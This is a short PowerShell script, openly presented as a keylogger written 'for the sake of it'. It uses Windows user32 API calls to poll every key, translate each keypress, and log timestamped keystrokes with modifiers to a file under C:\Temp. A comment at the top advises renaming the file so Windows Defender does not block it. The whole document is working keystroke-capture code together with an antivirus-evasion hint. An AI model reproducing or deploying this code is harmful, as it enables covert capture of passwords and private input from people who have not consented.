# Keylogger in powershell for the sake of it
# Don't call the script "keylogger.ps1" or windows defender will try to block it

function Start-KeyLogger {
    param(
        [string]$Path = "C:\Temp\Inputs.log"
    )

    if (-not (Test-Path "C:\Temp")) {
        New-Item -Path "C:\Temp" -ItemType Directory -Force | Out-Null
    }

    $signatures = @'
    [DllImport("user32.dll", CharSet=CharSet.Auto, ExactSpelling=true)]
    public static extern short GetAsyncKeyState(int vKey);
    [DllImport("user32.dll")]
    public static extern int GetKeyboardState(byte[] keystate);
    [DllImport("user32.dll")]
    public static extern int ToUnicode(uint wVirtKey, uint wScanCode, byte[] lpkeystate, System.Text.StringBuilder pwszBuff, int cchBuff, uint wFlags);
    [DllImport("user32.dll")]
    public static extern uint MapVirtualKey(uint uCode, uint uMapType);
'@

    $API = Add-Type -MemberDefinition $signatures -Name 'Win32' -Namespace API -PassThru

    # Key translation
    $keyMap = @{
        8 = "[Backspace]"; 9 = "[Tab]"; 13 = "[Enter]"; 16 = "[Shift]"; 17 = "[Ctrl]"; 
        18 = "[Alt]"; 20 = "[CapsLock]"; 27 = "[Esc]"; 32 = "[Space]"; 91 = "[Win]"; 
        144 = "[NumLock]"; 160 = "[LShift]"; 161 = "[RShift]"; 162 = "[LCtrl]"; 
        163 = "[RCtrl]"; 164 = "[LAlt]"; 165 = "[RAlt]"
    }

    # State tracker
    $pressedKeys = @{}
    $exitStage = 0
    $logStream = [System.IO.StreamWriter]::new($Path, $true)
    $logStream.AutoFlush = $true

    Write-Host "John Keeloggins is coming for you..." -ForegroundColor Yellow
    Write-Host "Press CTRL+C to exit" -ForegroundColor Cyan

    try {
        while ($true) {
            # Check exit sequence
            if ([API.Win32]::GetAsyncKeyState(17) -band 0x8000) { # CTRL
                if ([API.Win32]::GetAsyncKeyState(67) -band 0x8000) { # C
                    $exitStage = 1
                }
                if ($exitStage -eq 1 -and ([API.Win32]::GetAsyncKeyState(90) -band 0x8000)) { # Z
                    break
                }
            }
            else {
                $exitStage = 0
            }

            # Update modifier states
            $shiftPressed = [API.Win32]::GetAsyncKeyState(16) -band 0x8000
            $ctrlPressed = [API.Win32]::GetAsyncKeyState(17) -band 0x8000
            $altPressed = [API.Win32]::GetAsyncKeyState(18) -band 0x8000

            # Scan all virtual keys
            for ($vkCode = 8; $vkCode -le 254; $vkCode++) {
                $keyState = [API.Win32]::GetAsyncKeyState($vkCode)
                
                if (($keyState -band 0x8000) -and -not $pressedKeys.ContainsKey($vkCode)) {
                    $pressedKeys[$vkCode] = $true
                    
                    # Get keyboard state
                    $kbState = New-Object byte[] 256
                    [API.Win32]::GetKeyboardState($kbState) | Out-Null

                    # Translate key
                    $scanCode = [API.Win32]::MapVirtualKey($vkCode, 0)
                    $char = New-Object System.Text.StringBuilder(5)
                    $ret = [API.Win32]::ToUnicode($vkCode, $scanCode, $kbState, $char, 5, 0)

                    # Build modifier prefix
                    $modifiers = @()
                    if ($shiftPressed) { $modifiers += "[Shift]" }
                    if ($ctrlPressed) { $modifiers += "[Ctrl]" }
                    if ($altPressed) { $modifiers += "[Alt]" }
                    $modString = if ($modifiers) { "$($modifiers -join '+')+" } else { "" }

                    if ($ret -gt 0) {
                        $keyChar = if ($keyMap.ContainsKey($vkCode)) {
                            $keyMap[$vkCode]
                        } else {
                            $char.ToString()
                        }

                        # Log with modifiers
                        $timestamp = Get-Date -Format "HH:mm:ss.fff"
                        $logEntry = "$timestamp - ${modString}${keyChar}"
                        $logStream.WriteLine($logEntry)
                        Write-Host $keyChar -NoNewline
                    }
                    elseif ($keyMap.ContainsKey($vkCode)) {
                        # Log modifier key itself
                        $timestamp = Get-Date -Format "HH:mm:ss.fff"
                        $logEntry = "$timestamp - $($keyMap[$vkCode])"
                        $logStream.WriteLine($logEntry)
                        Write-Host $keyMap[$vkCode] -NoNewline
                    }
                }
                elseif (-not ($keyState -band 0x8000) -and $pressedKeys.ContainsKey($vkCode)) {
                    $pressedKeys.Remove($vkCode)
                }
            }
            Start-Sleep -Milliseconds 5
        }
    }
    finally {
        $logStream.Close()
        Write-Host "`nLog saved to: $Path" -ForegroundColor Green
    }
}

Start-KeyLogger
